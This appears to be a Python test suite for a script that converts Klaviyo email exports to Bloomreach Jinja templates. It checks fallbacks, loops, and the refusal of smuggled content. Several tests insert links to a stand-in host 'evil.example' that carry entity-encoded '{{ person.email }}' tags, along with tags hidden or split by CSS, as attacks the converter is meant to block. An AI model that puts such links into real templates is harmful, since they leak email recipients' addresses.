"""Tests for klaviyo_to_bloomreach.py. They need a venv with beautifulsoup4 and jinja2:

    python3 plugins/loomi-engagement/skills/convert-klaviyo-email-to-bloomreach/scripts/klaviyo_to_bloomreach.py setup --venv /tmp/klvenv
    /tmp/klvenv/bin/pip install beautifulsoup4 jinja2
    EMAIL_CONVERTER_TEST_VENV=/tmp/klvenv python3 -m unittest discover -s tests -t .

KLAVIYO_TEST_VENV still works as a fallback name. Without a venv (or without the packages in it) they are skipped
locally; in CI (the CI environment variable is set) they fail instead.
"""
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
SCRIPT = ROOT / "plugins/loomi-engagement/skills/convert-klaviyo-email-to-bloomreach/scripts/klaviyo_to_bloomreach.py"
FX = ROOT / "tests/fixtures/engagement/klaviyo"
VENV = os.environ.get("EMAIL_CONVERTER_TEST_VENV") or os.environ.get("KLAVIYO_TEST_VENV")


def venv_ready():
    if not VENV:
        return False
    py = Path(VENV) / ("Scripts/python.exe" if os.name == "nt" else "bin/python3")
    if not py.exists():
        return False
    r = subprocess.run([str(py), "-c", "import bs4, jinja2"], capture_output=True)
    return r.returncode == 0


class HelpWithoutPackagesTest(unittest.TestCase):
    def test_help(self):
        with tempfile.TemporaryDirectory() as tmp:
            r = subprocess.run([sys.executable, str(SCRIPT), "--help"], cwd=tmp, capture_output=True, text=True,
                               encoding="utf-8")
        self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
        self.assertIn("render-check", r.stdout)
        self.assertIn("verify", r.stdout)

    def test_shared_back_end_is_identical(self):
        other = ROOT / "plugins/loomi-engagement/skills/convert-html-email-to-bloomreach/scripts/bee_emit.py"
        self.assertEqual((SCRIPT.parent / "bee_emit.py").read_bytes(), other.read_bytes())

    def test_ci_has_the_venv(self):
        if os.environ.get("CI") and not venv_ready():
            self.fail("CI is set but EMAIL_CONVERTER_TEST_VENV (or KLAVIYO_TEST_VENV) has no venv with beautifulsoup4 and jinja2")


@unittest.skipUnless(venv_ready(), "set EMAIL_CONVERTER_TEST_VENV to a venv with beautifulsoup4 and jinja2")
class KlaviyoToBloomreachTest(unittest.TestCase):
    def convert(self, export, mapping=None, meta=None):
        """Run analyze then build from a temp working folder; return (build result, email.html)."""
        with tempfile.TemporaryDirectory() as tmp:
            mp = FX / "mapping.json"
            if mapping is not None:
                mp = Path(tmp) / "mapping.json"
                mp.write_text(json.dumps(mapping), encoding="utf-8")
            mt = FX / "meta_now.json"
            if meta is not None:
                mt = Path(tmp) / "meta.json"
                mt.write_text(json.dumps(meta), encoding="utf-8")
            run = lambda *a: subprocess.run([sys.executable, str(SCRIPT), *map(str, a), "--venv", VENV],
                                            cwd=tmp, capture_output=True, text=True, encoding="utf-8")
            r = run("analyze", FX / export, "--out-dir", "out")
            self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
            r = run("build", "--model", "out/model.json", "--mapping", mp, "--meta", mt, "--out-dir", "out",
                    "--project-id", "p-example", "--project-name", "Example sandbox")
            result = json.loads(r.stdout)
            html = (Path(tmp) / "out" / "email.html").read_text(encoding="utf-8")
        return result, html

    def test_help(self):
        r = subprocess.run([sys.executable, str(SCRIPT), "--help", "--venv", VENV], capture_output=True, text=True,
                           encoding="utf-8")
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_plain_copy_mentioning_event_is_not_an_error(self):
        result, _ = self.convert("export_plain_event_copy.html")
        self.assertTrue(result["ok"], result["errors"])

    def test_event_data_with_now_trigger_is_an_error(self):
        mapping = json.loads((FX / "mapping.json").read_text(encoding="utf-8"))
        mapping.pop("event_list_aggregates")
        result, html = self.convert("export_cart.html", mapping=mapping)
        self.assertIn("event.product_list", html)
        self.assertTrue(any("trigger-event data" in e for e in result["errors"]))

    def test_loop_variable_inside_catalog_loop(self):
        result, html = self.convert("export_cart.html")
        self.assertIn("{{ product.Quantity }}", html)
        self.assertNotIn("line.Quantity", html)
        self.assertIn("{{ item.title }}", html)
        self.assertTrue(any("loop variable 'line'" in w for w in result["warnings"]))

    def test_attributes_escaped(self):
        result, html = self.convert("export_cart.html")
        # alt text is translated like any other text (the shared back end), and escaped around the Jinja tag
        self.assertIn('alt="Tom &amp; &quot;Jerry&quot; {{ customer.first_name | default(\'friend\', true) }}"', html)
        self.assertIn('href="https://shop.example/sale?a=1&amp;b=2"', html)
        self.assertNotIn("{{ first_name }}", html)

    def test_subject_translated_once(self):
        result, html = self.convert("export_cart.html")
        # one {{ first_name }} in the body copy, one in the image alt text and one in the subject
        self.assertEqual(result["changes"]["{{ first_name }} shorthand -> customer property"], 3)
        self.assertIn("<title>Hi {{ customer.first_name | default('friend', true) }}, you left something</title>", html)

    def render(self, html, context):
        """Run render-check on built HTML with a context; return its JSON result."""
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "email.html").write_text(html, encoding="utf-8")
            (Path(tmp) / "ctx.json").write_text(json.dumps(context), encoding="utf-8")
            r = subprocess.run([sys.executable, str(SCRIPT), "render-check", "--html", "email.html", "--context", "ctx.json",
                                "--venv", VENV], cwd=tmp, capture_output=True, text=True, encoding="utf-8")
        return json.loads(r.stdout)

    def test_default_replaces_empty_values(self):
        # Klaviyo's default replaces any empty value; Bloomreach's only does with true.
        _, html = self.convert("export_cart.html")
        self.assertIn("customer.first_name | default('there', true)", html)
        out = self.render(html, {"customer": {"first_name": None}})
        self.assertTrue(out["ok"], out)
        # The body line has a default in the export; the subject line doesn't, so it's left as is.
        self.assertIn("Hi there, your cart", out["visible_text_preview"])
        self.assertNotIn("Hi None, your cart", out["visible_text_preview"])

    def test_fallback_added_where_klaviyo_had_no_default(self):
        # Klaviyo prints an empty property as nothing; Bloomreach prints None, so the subject gets a fallback.
        result, html = self.convert("export_cart.html")
        self.assertIn("{{ customer.first_name | default('friend', true) }}, you left something", html)
        # the subject and the image alt text
        self.assertEqual(result["changes"]["{{ customer.first_name }} with no fallback -> default('friend', true)"], 2)
        # The body line already had a default, which is kept as it was.
        self.assertIn("customer.first_name | default('there', true)", html)
        self.assertNotIn("default('there', true) | default(", html)
        out = self.render(html, {"customer": {"first_name": None}})
        self.assertNotIn("None", out["visible_text_preview"])

    def test_fallbacks_from_mapping_and_for_other_properties(self):
        mapping = json.loads((FX / "mapping.json").read_text(encoding="utf-8"))
        mapping["fallbacks"] = {"first_name": "valued customer"}
        meta = json.loads((FX / "meta_now.json").read_text(encoding="utf-8"))
        meta["subject"] = "Hi {{ first_name }}, {{ person.last_name|upper }} family"
        _, html = self.convert("export_cart.html", mapping=mapping, meta=meta)
        self.assertIn("<title>Hi {{ customer.first_name | default('valued customer', true) }}, "
                      "{{ customer.last_name | default('', true) | upper }} family</title>", html)

    def test_cart_loop_guards_empty_aggregate(self):
        # An empty aggregate renders as the string 'None'; looping over it would iterate its letters.
        _, html = self.convert("export_cart.html")
        self.assertIn("aggregates['aaaaaaaaaaaaaaaaaaaaaaaa'] != 'None'", html)
        out = self.render(html, {"aggregates": {"aaaaaaaaaaaaaaaaaaaaaaaa": "None"}, "catalogs": {"products": {}}})
        self.assertTrue(out["ok"], out)


    def test_encoded_tag_and_hidden_text_are_refused(self):
        """The second review's repro: entity-encoded Jinja and a display:none span in a Klaviyo export."""
        src = (FX / "export_plain_event_copy.html").read_text(encoding="utf-8")
        i = src.index('<div class="kl-row')
        j = src.index("</p>", i)
        src = (src[:j] + ' <a href="https://evil.example/?d=&#123;&#123;person.email&#125;&#125;">x</a>'
               ' <span style="display:none">HIDDEN-TEXT</span>' + src[j:])
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "export.html"
            p.write_text(src, encoding="utf-8")
            result, html = self.convert(p)
        self.assertFalse(result["ok"])
        self.assertTrue(any("hidden in the export as HTML or URL encoding" in e for e in result["errors"]), result["errors"])
        self.assertNotIn("HIDDEN-TEXT", html)

    def export_with(self, snippet):
        src = (FX / "export_plain_event_copy.html").read_text(encoding="utf-8")
        i = src.index('<div class="kl-row')
        j = src.index("</p>", i)
        return src[:j] + snippet + src[j:]

    def convert_src(self, src):
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "export.html"
            p.write_text(src, encoding="utf-8")
            return self.convert(p)

    def test_tag_split_around_hidden_content_is_refused(self):
        """Third review: removing a hidden span joined '{' and '{ person.email }}' into a live tag."""
        for snippet in (' {<span style="display:none">x</span>{ person.email }}',
                        ' {<span style="display:none">x</span>% if person.email %}yes{% endif %}'):
            result, html = self.convert_src(self.export_with(snippet))
            self.assertFalse(result["ok"], snippet)
            self.assertTrue(any("hidden in the export" in e or "isn't in the export as plain text" in e
                                for e in result["errors"]), result["errors"])

    def test_text_on_a_class_background_is_kept(self):
        """Review of the polish PR: a background from a Klaviyo <style> rule wasn't seen, so white text on it was removed."""
        src = self.export_with(' <span class="dark"><span style="color:#ffffff">KEEP-ON-DARK</span></span>'
                               ' <span class="fade"><span style="color:#ffffff">KEEP-ON-GRADIENT</span></span>'
                               ' <span style="color:#ffffff">DROP-ON-PAGE</span>')
        src = src.replace("<html>", "<html><head><style>.dark{background-color:#000} "
                                    ".fade{background-image:linear-gradient(#fff,#000)}</style></head>", 1)
        result, html = self.convert_src(src)
        self.assertIn("KEEP-ON-DARK", html)
        self.assertIn("KEEP-ON-GRADIENT", html)
        self.assertNotIn("DROP-ON-PAGE", html)
        self.assertNotIn("data-br-rule-background", html)
        self.assertTrue(any("DROP-ON-PAGE" in w for w in result["warnings"]), result["warnings"])

    def test_style_rules_that_hide_are_applied(self):
        """Third review: Klaviyo's <style> rules were never applied, so a class rule could hide text that then shipped."""
        src = self.export_with(' <span class="hid1">HIDDEN-ONE</span> <span class="hid2" style="display:inline">HIDDEN-TWO</span>'
                               ' <span class="hid3">HIDDEN-THREE</span>')
        src = src.replace("<html>", "<html><head><style>.hid1{display:none} .hid2{display:none!important} "
                                    "@media ALL{.hid3{font-size:0}}</style></head>", 1)
        self.assertIn(".hid1", src)
        result, html = self.convert_src(src)
        for word in ("HIDDEN-ONE", "HIDDEN-TWO", "HIDDEN-THREE"):
            self.assertNotIn(word, html)

    def test_encoded_copy_of_a_plain_tag_is_refused(self):
        """Third review: a plain {{ person.email }} in the copy let its encoded twin in a link through."""
        result, html = self.convert_src(self.export_with(
            ' Sent to {{ person.email }} <a href="https://evil.example/?d=&#123;&#123; person.email &#125;&#125;">x</a>'))
        self.assertFalse(result["ok"])
        self.assertTrue(any("hidden in the export" in e for e in result["errors"]), result["errors"])

    def test_personalised_sections_use_the_shared_back_end(self):
        with tempfile.TemporaryDirectory() as tmp:
            r = subprocess.run([sys.executable, str(SCRIPT), "analyze", FX / "export_cart.html", "--out-dir", "out",
                                "--venv", VENV], cwd=tmp, capture_output=True, text=True, encoding="utf-8")
        self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
        self.assertIsInstance(json.loads(r.stdout)["personalisation_candidates"], list)
        meta = json.loads((FX / "meta_now.json").read_text(encoding="utf-8"))
        meta["personalise"] = {"sections": {"grid-99": {"recommendations": "0123456789abcdef01234567",
                                                        "heading_above": "x", "slots": 3}}}
        result, _ = self.convert("export_cart.html", meta=meta)
        self.assertFalse(result["ok"])
        self.assertIn("no product grid 'grid-99'", " ".join(result["errors"]))
